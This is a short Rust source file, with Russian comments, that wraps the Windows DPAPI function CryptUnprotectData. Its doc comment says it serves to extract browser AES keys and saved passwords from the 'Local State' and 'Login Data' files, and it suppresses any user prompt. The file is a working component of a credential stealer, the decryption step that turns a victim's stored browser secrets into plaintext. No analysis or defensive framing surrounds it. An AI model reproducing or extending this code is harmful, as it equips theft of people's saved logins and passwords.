// rust | src/dpapi.rs | runtime: Windows | цель: расшифровка CryptUnprotectData (DPAPI)
#[cfg(windows)]
use std::ptr;
#[cfg(windows)]
use winapi::um::wincrypt::{
    CryptUnprotectData, CRYPT_INTEGER_BLOB, CRYPTPROTECT_UI_FORBIDDEN,
};

/// Расшифровывает DPAPI-защищённый буфер. Возвращает plaintext.
/// Используется для извлечения AES-ключей браузера и паролей из Local State / Login Data.
#[cfg(windows)]
pub fn unprotect(data: &[u8]) -> Option<Vec<u8>> {
    unsafe {
        let mut input = CRYPT_INTEGER_BLOB {
            cbData: data.len() as u32,
            pbData: data.as_ptr() as *mut u8,
        };
        let mut output = CRYPT_INTEGER_BLOB {
            cbData: 0,
            pbData: ptr::null_mut(),
        };

        let result = CryptUnprotectData(
            &mut input,
            ptr::null_mut(),
            ptr::null_mut(),
            ptr::null_mut(),
            ptr::null_mut(),
            CRYPTPROTECT_UI_FORBIDDEN,
            &mut output,
        );

        if result == 0 {
            return None;
        }

        let plain = std::slice::from_raw_parts(output.pbData, output.cbData as usize).to_vec();
        winapi::um::memoryapi::LocalFree(output.pbData as *mut _);
        Some(plain)
    }
}

#[cfg(not(windows))]
pub fn unprotect(_data: &[u8]) -> Option<Vec<u8>> {
    None
}